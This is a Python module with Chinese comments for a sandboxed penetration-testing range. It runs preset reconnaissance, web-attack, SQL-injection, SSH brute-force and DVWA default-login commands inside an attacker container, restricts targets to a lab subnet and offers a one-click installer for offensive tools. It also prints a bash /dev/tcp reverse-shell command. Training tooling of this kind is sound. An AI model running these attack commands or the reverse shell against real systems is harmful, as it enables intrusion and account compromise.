"""攻击动作库：对着靶机一键跑预设命令。

参考同类产品的 /api/attack/*：列出动作、在一个节点容器里执行。
区别是这里的动作都标了 requires（需要哪个工具），没装的会明确告诉你缺什么，
并且提供一键装机（Kali 源内 apt 装常用渗透工具）。

所有命令都在**攻击机容器内部**执行，不碰宿主；目标只允许沙盘网段内的地址。
"""

from __future__ import annotations

import re
import shlex
import subprocess
import threading
import time
from typing import Any

# ---------------------------------------------------------------------------
# 动作库。cmd 里的 {target} 会被替换成目标地址，{port} 换成端口。
# requires 是 "容器里必须有的命令"，没装前端会提示。
# ---------------------------------------------------------------------------
ACTIONS: list[dict[str, Any]] = [
    # ---- 侦察（开箱可用）----
    {"id": "ping", "name": "Ping 连通性", "category": "侦察", "requires": ["ping"],
     "cmd": "ping -c 4 -W 2 {target}", "timeout": 30, "danger": "low",
     "desc": "4 个 ICMP 包，验证链路通不通"},
    {"id": "http-head", "name": "HTTP 响应头", "category": "侦察", "requires": ["curl"],
     "cmd": "curl -s -I --max-time 8 http://{target}/", "timeout": 20, "danger": "low",
     "desc": "看 Server / X-Powered-By / 状态码，快速判断什么服务"},
    {"id": "http-body", "name": "HTTP 首页前 2KB", "category": "侦察", "requires": ["curl"],
     "cmd": "curl -s --max-time 8 http://{target}/ | head -c 2000", "timeout": 20, "danger": "low",
     "desc": "抓首页 HTML 看框架特征（title / generator / 表单）"},
    {"id": "dns", "name": "DNS 解析", "category": "侦察", "requires": ["dig"],
     "cmd": "dig +short {target}", "timeout": 15, "danger": "low",
     "desc": "正向解析，确认域名指向"},
    {"id": "tcp-probe", "name": "TCP 端口探测（常用 16 个）", "category": "侦察", "requires": ["bash"],
     # 用 bash 的 /dev/tcp：不依赖 nc / nmap，Linux 容器里一定有 bash
     "cmd": ("for p in 21 22 23 25 53 80 110 143 443 445 1433 3306 3389 5432 6379 8080; do "
             "timeout 1 bash -c \"echo > /dev/tcp/{target}/$p\" 2>/dev/null && echo \"$p open\"; "
             "done; echo '-- 扫描结束 --'"),
     "timeout": 60, "danger": "low", "desc": "不开 nmap 也能看常用端口开没开（bash /dev/tcp）"},

    # ---- 侦察（要装工具）----
    {"id": "nmap-fast", "name": "Nmap 快速扫描", "category": "侦察", "requires": ["nmap"],
     "cmd": "nmap -sV -Pn --top-ports 100 {target}", "timeout": 120, "danger": "medium",
     "desc": "Top 100 端口 + 服务版本识别"},
    {"id": "nmap-full", "name": "Nmap 全端口", "category": "侦察", "requires": ["nmap"],
     "cmd": "nmap -p- -Pn --min-rate 2000 {target}", "timeout": 300, "danger": "medium",
     "desc": "1-65535 全扫，速度快但噪声大"},
    {"id": "whatweb", "name": "WhatWeb 指纹", "category": "侦察", "requires": ["whatweb"],
     "cmd": "whatweb -a 3 http://{target}/", "timeout": 90, "danger": "medium",
     "desc": "识别 CMS / 框架 / 中间件版本"},
    {"id": "gobuster", "name": "Gobuster 目录爆破", "category": "侦察", "requires": ["gobuster"],
     "cmd": "gobuster dir -u http://{target}/ -w /usr/share/wordlists/dirb/common.txt -t 20 --no-error -q",
     "timeout": 180, "danger": "medium", "desc": "扫常见目录/文件，找后台和备份文件"},

    # ---- Web 攻击 ----
    {"id": "nikto", "name": "Nikto 漏洞扫描", "category": "Web 攻击", "requires": ["nikto"],
     "cmd": "nikto -h http://{target}/ -maxtime 60s -nointeractive", "timeout": 120, "danger": "medium",
     "desc": "常见 Web 漏洞/危险文件/配置问题"},
    {"id": "sqlmap", "name": "sqlmap 注入探测", "category": "Web 攻击", "requires": ["sqlmap"],
     "cmd": "sqlmap -u \"http://{target}/?id=1\" --batch --level=1 --risk=1 --flush-session --output-dir=/tmp/sqlmap",
     "timeout": 240, "danger": "high", "desc": "GET 参数注入探测（DVWA/SQLi-Labs 这类）"},
    {"id": "dvwa-login", "name": "DVWA 默认口令登录测试", "category": "Web 攻击", "requires": ["curl"],
     "cmd": ("curl -s -i -c /tmp/dvwa.jar --max-time 10 "
             "-d 'username=admin&password=password&Login=Login' "
             "http://{target}/login.php | head -20"),
     "timeout": 30, "danger": "low", "desc": "用 admin/password 试 DVWA 默认口令"},

    # ---- 口令爆破 ----
    {"id": "hydra-ssh", "name": "Hydra SSH 爆破（小字典）", "category": "口令爆破", "requires": ["hydra"],
     "cmd": ("hydra -l root -P /usr/share/wordlists/metasploit/unix_passwords.txt "
             "-t 4 -f -V ssh://{target}"),
     "timeout": 240, "danger": "high", "desc": "用 Kali 自带小字典跑 SSH，别在真实环境乱来"},

    # ---- 后渗透 ----
    {"id": "reverse-shell", "name": "反弹 Shell（监听 + 连接）", "category": "后渗透", "requires": ["nc"],
     "cmd": ("echo '在本机起监听：nc -lvnp 4444'; "
             "echo '在目标上执行：bash -i >& /dev/tcp/{target}/4444 0>&1'; "
             "echo '（这里只打印命令，不自动执行）'"),
     "timeout": 15, "danger": "high", "desc": "打印一对命令，手工在两端执行"},

    # ---- 靶场验证 ----
    {"id": "check-webup", "name": "靶机存活检查", "category": "靶场验证", "requires": ["curl"],
     "cmd": ("for u in / /login.php /index.php /vulnerabilities/sqli/ /setup.php; do "
             "code=$(curl -s -o /dev/null -w '%{http_code}' --max-time 5 \"http://{target}$u\"); "
             "echo \"$code  $u\"; done"),
     "timeout": 60, "danger": "low", "desc": "挨个探常见路径，看靶场起没起、哪个页面能用"},
]

BY_ID = {a["id"]: a for a in ACTIONS}

# docker exec -t 会给 curl 等命令开 tty，输出里带 ANSI 颜色码（[1m 之类），
# 前端 <pre> 里会显示成乱码方块，统一剥掉
# 除了 CSI（\x1b[1m 这种），curl 还会输出 OSC 8 超链接（\x1b]8;;url\x1b\\），
# 两种都要剥，否则前端 <pre> 里会漏出方框乱码
ANSI_RE = re.compile(r"\x1b\[[0-9;?]*[a-zA-Z]|\x1b\][^\x07\x1b]*(?:\x07|\x1b\\)")


def strip_ansi(text: str) -> str:
    return ANSI_RE.sub("", text).replace("\r\n", "\n").replace("\r", "\n")


# 沙盘网段：只允许对这些地址动手
ALLOWED_TARGET_RE = re.compile(r"^(10\.66\.\d{1,3}\.\d{1,3}|127\.0\.0\.1|localhost)$")

# 一键装机用到的包
TOOL_PACKAGES = ["nmap", "sqlmap", "hydra", "gobuster", "nikto", "whatweb", "netcat-openbsd", "wget"]

_install_tasks: dict[str, dict[str, Any]] = {}
_install_lock = threading.Lock()


class AttackError(RuntimeError):
    pass


def actions_with_status(container: str | None) -> list[dict[str, Any]]:
    """列出动作，附带"这个容器里工具装了没"。"""
    found: dict[str, bool] = {}
    if container:
        names = {t for a in ACTIONS for t in a.get("requires", [])}
        for t in names:
            found[t] = _has_tool(container, t)
    out: list[dict[str, Any]] = []
    for a in ACTIONS:
        row = dict(a)
        reqs = a.get("requires", [])
        row["missing"] = [t for t in reqs if container and not found.get(t, False)]
        row["ready"] = not row["missing"]
        out.append(row)
    return out


def _has_tool(container: str, tool: str) -> bool:
    try:
        p = subprocess.run(
            ["docker", "exec", container, "sh", "-c", f"command -v {shlex.quote(tool)}"],
            capture_output=True, text=True, timeout=15,
        )
        return p.returncode == 0 and bool(p.stdout.strip())
    except (OSError, subprocess.SubprocessError):
        return False


def validate_target(target: str) -> str:
    t = (target or "").strip()
    if not t:
        raise AttackError("目标不能为空")
    # 允许 host:port 写法，校验时只看主机部分
    host = t.rsplit(":", 1)[0] if t.count(":") == 1 else t
    if not ALLOWED_TARGET_RE.match(host):
        raise AttackError(f"目标 {host} 不在沙盘网段内（只允许 10.66.x.x / 127.0.0.1）")
    if not re.fullmatch(r"[0-9a-zA-Z\.\-:]{1,64}", t):
        raise AttackError("目标里含有非法字符")
    return t


def run_action(container: str, action_id: str, target: str, port: int | None = None) -> dict[str, Any]:
    action = BY_ID.get(action_id)
    if not action:
        raise AttackError(f"没有这个动作：{action_id}")
    tgt = validate_target(target)
    if port:
        tgt = f"{tgt.rsplit(':', 1)[0]}:{int(port)}"

    for tool in action.get("requires", []):
        if not _has_tool(container, tool):
            raise AttackError(f"容器里没有 {tool}，先在「工具箱」里点一键装工具")

    cmd = action["cmd"].replace("{target}", tgt.rsplit(":", 1)[0]).replace("{port}", str(port or 80))
    timeout = int(action.get("timeout") or 120)
    t0 = time.time()
    try:
        p = subprocess.run(
            ["docker", "exec", "-t", container, "sh", "-c", cmd],
            capture_output=True, text=True, timeout=timeout,
        )
        out = (p.stdout or "") + (("\n[stderr]\n" + p.stderr) if p.stderr.strip() else "")
        rc = p.returncode
    except subprocess.TimeoutExpired as e:
        raw = e.stdout
        if isinstance(raw, (bytes, bytearray)):
            partial = raw.decode("utf-8", "replace")
        else:
            partial = raw or ""
        out = partial + f"\n[超时 {timeout}s，已终止]"
        rc = 124
    return {
        "action": action_id,
        "name": action["name"],
        "target": tgt,
        "cmd": cmd,
        "exit_code": rc,
        "output": strip_ansi(out)[-20000:],   # 剥 ANSI，也别把整页 HTML 全塞回去
        "elapsed_ms": round((time.time() - t0) * 1000, 0),
    }


def _run_install(container: str) -> None:
    task = _install_tasks[container]
    task.update({"status": "installing", "last": "apt-get update…"})
    script = (
        "rm -f /etc/profile.d/shapan-proxy.sh; "
        "unset http_proxy https_proxy HTTP_PROXY HTTPS_PROXY; "
        "export DEBIAN_FRONTEND=noninteractive; "
        "apt-get update -qq && apt-get install -y -qq --no-install-recommends "
        + " ".join(TOOL_PACKAGES)
    )
    try:
        p = subprocess.run(["docker", "exec", container, "sh", "-lc", script],
                           capture_output=True, text=True, timeout=1800)
    except subprocess.TimeoutExpired:
        task.update({"status": "error", "last": "装机超时（>30 分钟）"})
        return
    except (OSError, subprocess.SubprocessError) as e:
        task.update({"status": "error", "last": str(e)[:200]})
        return
    if p.returncode == 0:
        task.update({"status": "done", "last": "工具装好了"})
    else:
        tail = ((p.stderr or "") + (p.stdout or "")).strip().splitlines()[-3:]
        task.update({"status": "error", "last": " / ".join(tail)[:300]})


def start_install(container: str) -> dict[str, Any]:
    with _install_lock:
        cur = _install_tasks.get(container)
        if cur and cur.get("status") == "installing":
            return dict(cur)
        _install_tasks[container] = {"status": "installing", "last": "排队中", "started": time.time()}
        snap = dict(_install_tasks[container])
    threading.Thread(target=_run_install, args=(container,), daemon=True).start()
    return snap


def install_status(container: str) -> dict[str, Any]:
    with _install_lock:
        task = _install_tasks.get(container)
    return dict(task) if task else {"status": "idle", "last": ""}
